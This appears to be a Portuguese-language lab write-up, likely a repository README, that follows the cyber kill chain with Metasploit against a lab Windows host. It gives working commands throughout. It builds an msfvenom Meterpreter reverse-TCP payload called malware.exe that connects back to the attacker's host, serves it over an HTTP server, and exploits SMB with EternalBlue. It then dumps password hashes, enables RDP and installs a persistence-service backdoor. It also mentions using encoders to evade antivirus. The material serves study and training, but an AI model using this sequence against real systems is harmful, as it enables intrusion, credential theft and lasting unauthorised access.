# Cyber-Kill-Chain-com-Metasploit

# RECONHECIMENTO

Fase responsavel por reconhecer o ambiente, portas, vulnerabilidades

1. Criando BD Pentest para Armazenar os resultados 
```bash
workspace -a pentest
```

2. NMAP - Descobrindo todos os IPs da Rede 75 e armazenando no BD
```bash
db_nmap 192.168.75.0/24
hosts
```

![Recon](evidence/r1.png)

3. Descobrindo todos os hosts com os IPs no BD
```bash
use auxiliary/scanner/netbios/nbname
hosts -R
exploit
```

![Recon](evidence/r2.png)

4. Hosts descobertos
hosts

![Recon](evidence/r3.png)

Vamos utilizar a maquina 131

6. Descobrindo as portas e os serviços 
```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.75.131
exploit
```

![Recon](evidence/r4.png)

Comando mostra os serviços que estão nas maquinas
```bash
services
```

![Recon](evidence/r5.png)

Identificado as portas 130 e 445 do SMB.

Enumerando as vulnerabilidades de SMB da maquina
```bash
nmap --script smb-vuln* -p139,445 192.168.75.131
```
![Recon](evidence/r6.png)

Vamos explorar essa vulnerabilidade do Eternal Blue

Essa fase também é responsavel por identificar os mecanismos de defesa, e utilizar um encoder para evasão das defesas

Um encoder modifica o binário do script do Payload para fazer o by-pass do antivírus do alvo.


### 1. Scan de todas as portas

# ARMAMENTO

Após identificar as vulnerabilidades, nessa fase vamos realizar os exploits das vulnerabilidades reconhecidas.

O `msfvenom` gera um payload em vários formatos, como `.exe`, `.dll`, script etc.

É importante utilizar encoder para evasão das defesas, porém não vamos fazer nesse pentest.
Como não tem encoder, se for jogar em um VirusTotal, vai acusar.

**Criado um reverse TCP com o Meterpreter utilizando o `msfvenom`, chamado `malware.exe`.**

```bash
msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.75.130 lport=666 -f exe -o /home/kali/attack/malware.exe
```


![Arm](evidence/a1.png)



Criar um Resource Script com um payload do `Meterpreter`, permitindo iniciar o listener que vai ficar aguardando a conexão.

Meterpreter é um payload do Metasploit que permite estabelecer uma sessão interativa com o sistema remoto.

**Resource Script**

```bash
nano /usr/share/metasploit-framework/scripts/resource/eternal.rc
```

```text
use exploit/multi/handler
use payload/windows/meterpreter/reverse_tcp
set LHOST 192.168.75.130
set LPORT 666
exploit
```

# ENTREGA

Uma das fases mais difíceis, onde o objetivo é disponibilizar o payload para o Alvo executar.

Existem diferentes métodos de entrega, como:

- Pendrive: utilização de mídia removível.
- GoPhish: simulação de campanhas de phishing.
- SEToolkit: simulação de técnicas de Engenharia Social.
- Servidor HTTP: disponibilização do arquivo para download pela rede.

Vamos usar um server HTTP para que o Alvo baixe o arquivo

Abre o server HTTP
```bash
python3 -m http.server 80
```

![Entrega](evidence/e1.png)

O comando inicia um servidor HTTP na porta 80, disponibilizando o arquivo `malware.exe` que esta no diretorio.

![Entrega](evidence/e2.png)

# EXPLORAÇÃO

Executa o listener e espera o cliente executar o malware.exe para se conectar

Reverseshell consegue navegador o ambiente, coletar informações etc

Eternal Blue

```bash
search type:exploit eternal blue
use exploit/windows/smb/ms17_010_eternalblue
show options
set RHOSTS 192.168.75.131
exploit
```

Acesso com Sucesso.

![Exp](evidence/ex1.png)

Testando comandos na maquina alvo.

![Exp](evidence/ex2.png)

Explorando o Hashdump

![Exp](evidence/ex3.png)

Acesso o Shell

![Exp](evidence/ex4.png)

# INSTALAÇÃO

Fase responsavel por instalar mecanismos para acesso posteriores

Vamos Habilitar um RDP e colocar um Persistence Service (Backdoor)

Habilitando um RDP (Remote Desktop Protocol) na maquina através da sessão aberta com o Meterpreter

```bash
use post/windows/manage/enable_rdp
show options
sessions
set session 2
show options
run
```

Opções

![Inst](evidence/i1.png)

Sessão aberta do Meterpreter que vamos utilizar

![Inst](evidence/i2.png)

Instalado o RDP.

![Inst](evidence/i3.png)

-----

Instalando um serviço de Backdoor na porta 445 com o Persistence Service para conexões futuras.

```bash
use exploit/windows/local/persistence_service
show options
set session 2
set service_description ServicoPersistencia
set service_name Persistencia
set remote_exe_name svcpst.exe
show options
set lport 4445
show options
run
```

Opções do persistence_service.

![Inst](evidence/i4.png)

Instalado o serviço.

![Inst](evidence/i5.png)

Serviço rodando na maquina alvo

![Inst](evidence/i6.png)







